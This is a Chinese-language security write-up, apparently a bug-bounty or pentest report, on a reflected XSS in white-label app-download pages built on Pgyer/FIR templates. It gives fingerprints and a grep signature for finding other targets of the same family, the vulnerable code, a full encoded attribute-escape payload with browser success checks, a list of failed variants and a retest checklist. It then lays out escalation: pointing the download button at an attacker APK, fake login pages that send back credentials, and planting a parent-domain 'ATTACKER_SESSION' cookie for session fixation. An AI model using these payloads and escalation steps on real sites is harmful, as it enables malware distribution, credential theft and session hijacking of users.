# 品牌下载前台 release_id 属性逃逸 → 任意 JS + 父域 Cookie 固定

## 1. 指纹与前置
- 品牌有独立下载子域（形如 `download.<brand>`、`app.<brand>`），页面由第三方应用分发（Pgyer/蒲公英、FIR 等）白标模板渲染。
- 页面 HTML 极简、正文由前端 bundle 渲染（`Server: nginx/1.18.0 (Ubuntu)` 常见），所有静态 JS 落在第三方 CDN 域（如 `static-fir.appmeta.cn`）。
- 页脚有「语言切换」链接，模板中为：
  ```html
  <a href="{{langUrl}}lang=en">
  ```
- 无需登录、无需供应商账号、无需修改任何 App 配置。

## 2. 静态定位 sink
抓页面引用的 `download.js`（文件名形如 `1316dbdf.download.js`），关注两处：

```js
// download.js：直接把查询参数拼进 langUrl，无 encodeURIComponent
Mark.globals.langUrl = location.href.split("?")[0]
                     + "?release_id=" + params.release_id + "&";
```
```js
// markup.js：Mark.up 为纯字符串替换，模板里没有 HTML 转义 pipe
// footer 模板：<a href="{{langUrl}}lang=en">
```
即 `release_id` → `langUrl` → `href="..."` 全程零编码，双引号可直接闭合属性。

> 判断同族目标：grep `Mark.globals` / `langUrl=location.href.split` / `{{langUrl}}` 三者同现即同构。

## 3. 复现（反射型，判据可量化）
```http
GET /akys?release_id=%22%3E%3Cimg%20src%3D%22http%3A%2F%2F127.0.0.1%3A1%2Fx%22%20onerror%3D%22window.__x%3D1%22%3E%3Cdetails%20open%20ontoggle%3D%22window.__y%3D2%22%3E HTTP/1.1
Host: download.<brand>
User-Agent: Mozilla/5.0 (headless chromium)
Accept: text/html
```
解码后注入串：
```html
"><img src="http://127.0.0.1:1/x" onerror="window.__x=1"><details open ontoggle="window.__y=2">
```
判据（浏览器内，必须用真实渲染而非 curl 源码）：
- `document.title` 仍为品牌名（说明是同一页面，非错误页）；
- `main.innerHTML` 长度正常（如 13KB 量级）；
- `window.__x === 1` 且 `window.__y === 2`（两个独立事件均触发，排除运气）；
- DOM 中出现未转义的 `<img ... onerror=...>` 与 `<details open ontoggle=...>`。

对照探针：`insertAdjacentHTML` 探针 `e=1,t=1` 说明页面上下文本身可执行内联事件，用于区分「注入没成功」和「CSP 拦了执行」。

## 4. 影响升级

### 4.1 换包 / 钓鱼
任意 JS 可改下载按钮的 `href` 指向攻击者 APK，或 `document.body.innerHTML` 成品牌风格登录页回传账号密码。因该页是官网「Android 下载」按钮的官方落点，URL 与域名都"看起来对"。

### 4.2 跨子域会话固定 / 投毒
在下载子域执行：
```js
document.cookie = 'token=ATTACKER_SESSION; domain=<brand父域>; path=/';
```
- `document.cookie` 允许 `Domain=` 为父域（同站子域），于是产生一条**域级** cookie；
- 受害者之后在 `www.<brand>` 登录，`document.cookie` 出现两条同名：
  `token=ATTACKER_SESSION; token=VICTIM_LOGIN`
- 前端用 js-cookie 取值时取**首个匹配**（先创建者在前）→ 命中攻击者值；
- 应用登出只删 host-only 的那条，植入的域级 cookie **残留**，可长期固定。

### 4.3 能力边界（写进报告避免夸大）
- 主站登录 token 若是 **host-only**（`Set-Cookie` 无 `Domain=`），子域**无法读取、也无法覆盖**它；
- 因此不是"直接窃取会话"，而是"首匹配投毒 + 登出后残留 + 固定会话"；
- 若主站 token 本身带 `Domain=.父域`，则升级为直接读取 → 完全会话劫持。

## 5. 已验证不成立的变体（别再重复试）
| 变体 | 结果 |
|---|---|
| `release_id` 放 path：`/akys%22%3E...` | 不注入（URL 序列化编码） |
| `release_id` 放 hash：`#%22%3E...` | 不注入 |
| App 配置字段（应用名/版本等） | 经 `L()` 转义后输出（用 Node 跑真实 markup.js 对照确认） |
| curl 直接看响应体 | 只见 `{{langUrl}}` 字面量，会误判"不反射"——必须浏览器渲染 |

## 6. 复测清单
1. 确认路径仍是 `/akys`、bundle 里 `langUrl` 拼接仍在；
2. 基线：`GET /akys` 200 + 页面正常渲染；
3. 注入：`window.__x/__y` 双事件；
4. 若 CDN 对测试出口不可达：用同字节本地 bundle 路由供应（校验 sha256 一致），逻辑等价；
5. Cookie：同浏览器既验证「先植后登取到植入值」，又验证「登出后植入值残留」，同时明确记录主站 token 是否 host-only。